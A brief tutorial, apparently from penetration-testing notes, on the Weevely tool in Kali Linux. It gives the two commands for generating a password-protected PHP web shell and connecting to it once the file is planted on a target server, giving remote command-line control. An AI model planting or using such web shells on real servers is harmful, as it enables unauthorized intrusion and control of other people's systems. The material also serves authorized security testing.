## Weevely

Weevely is a useful command line tool that comes baked into Kali Linux, that allows you to generate a password protected web shell scripts, in which you can then push to a target web server, and then execute, allowing you to preform actions on the remote server, using your native CLI interface. it is much more useful then a web shell that is accessed in the browser, as you can format standard commands for the target in your CLI.

Usage:

To generate a weevely script use the following:

```weevely generate *password*```

This creates a file in your current directory names "weevely.php", now place this file on the remote server.

To execure the shell, and begin using it:

```weevely http://server/dir/weevely.php *password*```

This is using the server IP, and the file location of the weevely script, followed by the password you set.

You will now have a CLI shell for sending commands to the remote server.